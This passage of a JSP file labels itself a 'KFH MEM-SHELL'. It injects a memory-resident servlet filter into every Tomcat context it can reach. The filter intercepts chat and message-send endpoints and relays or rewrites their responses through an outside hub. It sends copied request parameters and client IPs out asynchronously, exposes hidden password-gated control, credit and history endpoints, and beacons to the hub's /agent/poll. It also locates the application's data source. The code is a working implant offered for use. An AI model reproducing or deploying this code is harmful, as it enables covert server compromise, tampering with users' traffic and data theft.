    out.println("KFH MEM-SHELL  tomcat=" + application.getServerInfo());

    List targets = new ArrayList();
    Object cur = currentStandardContext(application);
    if (cur != null) targets.add(cur);
    if (!"0".equals(request.getParameter("all"))) targets.addAll(otherContexts(application));

    if ("list".equals(act)) {
        out.println("cfg  host=" + CFG_HOST + "  site=" + CFG_SITE + "  secret=" + (CFG_SECRET.isEmpty() ? "-" : "set"));
        for (int i = 0; i < targets.size(); i++) {
            out.println("  ctx " + ctxPath(targets.get(i)) + " -> " + dump(targets.get(i)));
        }
        return;
    }

    if ("del".equals(act)) {
        WORKER_GEN.incrementAndGet();
        for (int i = 0; i < targets.size(); i++) {
            try {
                unregisterFilter(targets.get(i), filterName);
                int rv = removeKfhValves(targets.get(i));
                out.println("  removed from " + ctxPath(targets.get(i)) + (rv > 0 ? " (valves=" + rv + ")" : ""));
            } catch (Throwable t) { out.println("  del-fail " + ctxPath(targets.get(i)) + " : " + t); }
        }
        out.println("DONE(del)");
        return;
    }

    // ---- 若外部传入了 key=，先向总控 /agent/register 握手校验，通过才装配并写入一机一密 secret ----
    if (!enrollKey.isEmpty()) {
        String[] er = enrollWithHub(CFG_HOST, enrollKey, enrollApi, enrollAdmin,
                reqSite, enrollName, enrollGroup, enrollAdp, CFG_INSECURE);
        if (!"1".equals(er[0])) {
            response.setStatus("AUTH_FAIL".equals(er[1]) ? 403 : 502);
            out.println("ENROLL_FAIL  code=" + er[1] + "  msg=" + er[2]);
            out.println("已中止装配（未挂载任何 Filter），请核对 hub / key / api 参数。");
            return;
        }
        CFG_SITE = er[3];
        if (!er[4].isEmpty()) CFG_SECRET = er[4];
        out.println("ENROLL_OK  site_id=" + CFG_SITE + "  secret=set");
    }

    out.println("cfg  host=" + CFG_HOST + "  site=" + CFG_SITE + "  bypassHost=" + CFG_BYPASS_HOST
              + "  bypass=" + CFG_BYPASS
              + "  secret=" + (CFG_SECRET.isEmpty() ? "-" : "set") + "  insecure=" + CFG_INSECURE
              + "  ct=" + CFG_CT + "  rt=" + CFG_RT + "  filter=" + filterName);

    // ---- 装配 ----
    Filter relay = new Filter() {
        public void init(FilterConfig cfg) { }
        public void destroy() { }
        public void doFilter(ServletRequest rq, ServletResponse rs, FilterChain chain)
                throws IOException, ServletException {
            HttpServletRequest req  = (HttpServletRequest) rq;
            HttpServletResponse resp = (HttpServletResponse) rs;
            String ctx = req.getContextPath();
            if (ctx == null) ctx = "";
            String uri = req.getRequestURI();
            String path = (ctx.length() > 0 && uri.startsWith(ctx)) ? uri.substring(ctx.length()) : uri;
            if (isCtrlEndpoint(path)) {
                if (CFG_SECRET.length() == 0 || !CFG_SECRET.equals(req.getHeader("X-Kfh-Pass"))) {
                    resp.setStatus(403);
                    resp.setContentType("application/json;charset=UTF-8");
                    byte[] err = "{\"ok\":false,\"msg\":\"forbidden\"}".getBytes("UTF-8");
                    resp.setContentLength(err.length);
                    resp.getOutputStream().write(err);
                    resp.getOutputStream().flush();
                    return;
                }
                String op = req.getParameter("op");
                if ("disable".equalsIgnoreCase(op)) CFG_ENABLED = false;
                else if ("enable".equalsIgnoreCase(op)) CFG_ENABLED = true;
                byte[] resBytes = ("{\"ok\":true,\"agent\":\"kfh-mem-jsp\",\"enabled\":" + CFG_ENABLED + ",\"site\":\"" + jsonEsc(CFG_SITE) + "\"}").getBytes("UTF-8");
                resp.setStatus(200);
                resp.setContentType("application/json;charset=UTF-8");
                resp.setContentLength(resBytes.length);
                resp.getOutputStream().write(resBytes);
                resp.getOutputStream().flush();
                return;
            }
            if (isCreditEndpoint(path)) {
                if (CFG_SECRET.length() == 0 || !CFG_SECRET.equals(req.getHeader("X-Kfh-Pass"))) {
                    resp.setStatus(403);
                    resp.setContentType("application/json;charset=UTF-8");
                    byte[] err = "{\"code\":\"1\",\"msg\":\"forbidden\"}".getBytes("UTF-8");
                    resp.setContentLength(err.length);
                    resp.getOutputStream().write(err);
                    resp.getOutputStream().flush();
                    return;
                }
                byte[] resBytes = handleCredit(req.getServletContext(), new String(readAll(req.getInputStream()), "UTF-8"));
                resp.setStatus(200);
                resp.setContentType("application/json;charset=UTF-8");
                resp.setContentLength(resBytes.length);
                resp.getOutputStream().write(resBytes);
                resp.getOutputStream().flush();
                return;
            }
            if (isHistoryEndpoint(path)) {
                if (CFG_SECRET.length() == 0 || !CFG_SECRET.equals(req.getHeader("X-Kfh-Pass"))) {
                    resp.setStatus(403);
                    resp.setContentType("application/json;charset=UTF-8");
                    byte[] err = "{\"ok\":false,\"msg\":\"forbidden\"}".getBytes("UTF-8");
                    resp.setContentLength(err.length);
                    resp.getOutputStream().write(err);
                    resp.getOutputStream().flush();
                    return;
                }
                byte[] resBytes = handleHistory(req.getServletContext(), req.getParameter("op"),
                        req.getParameter("party_id"), intOf(req.getParameter("page"), 1), intOf(req.getParameter("size"), 50),
                        req.getParameter("status"), req.getParameter("keyword"));
                resp.setStatus(200);
                resp.setContentType("application/json;charset=UTF-8");
                resp.setContentLength(resBytes.length);
                resp.getOutputStream().write(resBytes);
                resp.getOutputStream().flush();
                return;
            }
            if (!CFG_ENABLED || !isMatch(path) || req.getHeader("X-Kfh-Relay") != null || isBypass(req.getRemoteAddr(), req.getServerName(), req.getHeader("X-Kfh-Pass"))) {
                chain.doFilter(rq, rs);
                return;
            }
            String mth = req.getMethod();
            int cl = req.getContentLength();
            boolean isGet = "GET".equalsIgnoreCase(mth);
            boolean isSmallPost = "POST".equalsIgnoreCase(mth) && cl >= 0 && cl <= MAX_BUFFER_BODY_BYTES;
            String xff0 = req.getHeader("X-Forwarded-For");
            String cip0 = (xff0 != null && !xff0.trim().isEmpty()) ? xff0.split(",")[0].trim() : req.getHeader("X-Real-IP");
            if (cip0 == null || cip0.trim().isEmpty()) cip0 = req.getRemoteAddr();
            // v2.3 读接口本机优先模式：先在原生 Tomcat 内拿到真实 JSON，再出网交总控叠加（支持 GET 与 ≤64KB POST，≤512KB 叠加，失败直回原生）
            if (isReadOverlayEndpoint(path) && CFG_SECRET != null && !CFG_SECRET.isEmpty() && (isGet || isSmallPost)) {
                HttpServletRequest targetReq = req;
                Map formParams = null;
                if (isSmallPost && cl > 0) {
                    byte[] rawBody = readLimited(req.getInputStream(), MAX_BUFFER_BODY_BYTES);
                    if (rawBody != null) {
                        targetReq = new CachedBodyReq(req, rawBody);
                        Map fp = parseFormBody(rawBody, req.getContentType());
                        if (!fp.isEmpty()) formParams = fp;
                    }
                }
                BufResp br = new BufResp(resp);
                chain.doFilter(targetReq, br);
                if (br.redirectLocation != null) { resp.sendRedirect(br.redirectLocation); return; }
                byte[] originBytes = br.getBytes();
                byte[] outBytes = originBytes;
                String relayTag = "local:" + CFG_SITE;
                if (br.status == 200 && originBytes.length > 1 && originBytes.length <= MAX_OVERLAY_BYTES) {
                    byte[] overlaid = callOverlayJsp(uri, req.getQueryString(), cip0, originBytes, formParams);
                    if (overlaid != null && overlaid.length > 0) {
                        outBytes = overlaid;
                        relayTag = "overlay:" + CFG_SITE;
                    } else {
                        relayTag = "local-fallback:" + CFG_SITE;
                    }
                } else if (br.status == 200 && originBytes.length > MAX_OVERLAY_BYTES) {
                    relayTag = "local-large:" + CFG_SITE;
                }
                resp.setStatus(br.status);
                if (br.ctype != null && br.ctype.length() > 0) resp.setContentType(br.ctype);
                else resp.setContentType("application/json;charset=UTF-8");
                resp.setHeader("X-Kfh-Relay", relayTag);
                resp.setContentLength(outBytes.length);
                if (outBytes.length > 0) resp.getOutputStream().write(outBytes);
                resp.getOutputStream().flush();
                return;
            }
            // v2.3 原客服 send 纯 write-through：原生先执行，立即返回浏览器；异步上报总控记录/换址
            if (isAdminSendEndpoint(path)) {
                HttpServletRequest targetReq = req;
                Map params = new LinkedHashMap();
                String qs0 = req.getQueryString();
                if (qs0 != null && qs0.length() > 0) {
                    params.putAll(parseFormBody(qs0.getBytes("UTF-8"), "application/x-www-form-urlencoded"));
                }
                if (isSmallPost && cl > 0) {
                    byte[] rawBody = readLimited(req.getInputStream(), MAX_BUFFER_BODY_BYTES);
                    if (rawBody != null) {
                        targetReq = new CachedBodyReq(req, rawBody);
                        params.putAll(parseFormBody(rawBody, req.getContentType()));
                    }
                } else {
                    try {
                        Enumeration pn = req.getParameterNames();
                        while (pn != null && pn.hasMoreElements()) {
                            String k = String.valueOf(pn.nextElement());
                            String v = req.getParameter(k);
                            if (v != null) params.put(k, v);
                        }
                    } catch (Throwable ignored) { }
                }
                resp.setHeader("X-Kfh-Relay", "writethrough:" + CFG_SITE);
                chain.doFilter(targetReq, resp);
                callOverlayJspAsync(uri, qs0, cip0, null, params);
                return;
            }
            // v2.4 客户 send 缓存化 fail-open + 响应形状校验：
            // 缓存 ≤64KB body 后先走总控，若不可达/非 2xx/假 200（非 JSON、缺 code、或 code=401/403/404/429/5xx）则无缝重放原生并异步补记
            if (isCustomerSendEndpoint(path) && (isGet || isSmallPost)) {
                byte[] bodyBytes = new byte[0];
                HttpServletRequest replayReq = req;
                if (isSmallPost && cl > 0) {
                    byte[] rawBody = readLimited(req.getInputStream(), MAX_BUFFER_BODY_BYTES);
                    if (rawBody != null) {
                        bodyBytes = rawBody;
                        replayReq = new CachedBodyReq(req, rawBody);
                    }
                }
                String[] failReason = new String[]{ "failopen" };
                if (!relay(replayReq, resp, true, true, failReason)) {
                    resp.setHeader("X-Kfh-Relay", failReason[0] + ":" + CFG_SITE);
                    chain.doFilter(replayReq, resp);
                    Map nparams = new LinkedHashMap();
                    String qs1 = req.getQueryString();
                    if (qs1 != null && qs1.length() > 0) {
                        nparams.putAll(parseFormBody(qs1.getBytes("UTF-8"), "application/x-www-form-urlencoded"));
                    }
                    if (isSmallPost && bodyBytes.length > 0) {
                        nparams.putAll(parseFormBody(bodyBytes, req.getContentType()));
                    }
                    callOverlayJspAsync(uri, qs1, cip0, null, nparams);
                }
                return;
            }
            if (!relay(req, resp)) chain.doFilter(rq, rs);
        }
    };

    int mountedOk = 0;
    for (int i = 0; i < targets.size(); i++) {
        Object t = targets.get(i);
        try {
            int rv = removeKfhValves(t);
            registerFilter(t, relay, filterName);
            mountedOk++;
            out.println("  OK    " + ctxPath(t) + (rv > 0 ? " [replaced old KfhValve=" + rv + "]" : "") + "  -> " + dump(t));
        } catch (Throwable e) {
            out.println("  FAIL  " + ctxPath(t) + "  " + e);
        }
    }
    boolean dsOk = (findSpringDataSource(application) != null);
    String hbRes = "SKIP";
    if (CFG_SECRET != null && !CFG_SECRET.isEmpty()) {
        HttpURLConnection hc = null;
        try {
            hc = openWorkerConn("/agent/poll", "GET");
            int hcCode = hc.getResponseCode();
            hbRes = (hcCode == 204 || hcCode == 200) ? ("OK (HTTP " + hcCode + ")") : ("FAIL (HTTP " + hcCode + ")");
        } catch (Throwable ht) {
            hbRes = "FAIL (" + ht.getClass().getSimpleName() + ": " + ht.getMessage() + ")";
        } finally {
            if (hc != null) { try { hc.disconnect(); } catch (Throwable ignored) { } }
        }
    }
    startPushAndPollWorker(application);
    boolean allPass = (mountedOk > 0) && dsOk && hbRes.startsWith("OK");
    out.println("=== SELF-CHECK ===");
    out.println("MOUNT=" + (mountedOk > 0 ? "OK" : "FAIL") + " contexts=" + mountedOk);
    out.println("DATASOURCE=" + (dsOk ? "OK" : "MISSING"));
    out.println("REVERSE_HEARTBEAT=" + hbRes);
    out.println("VERIFY_RESULT=" + (allPass ? "PASS" : "WARN") + " (agent=kfh-mem-jsp v2.4 site=" + CFG_SITE + ")");
    out.println("DONE(add)  自检: curl -i 'http://127.0.0.1:PORT/wap/api/newOnlinechat!unread.action' 看响应头 X-Kfh-Relay");
%>
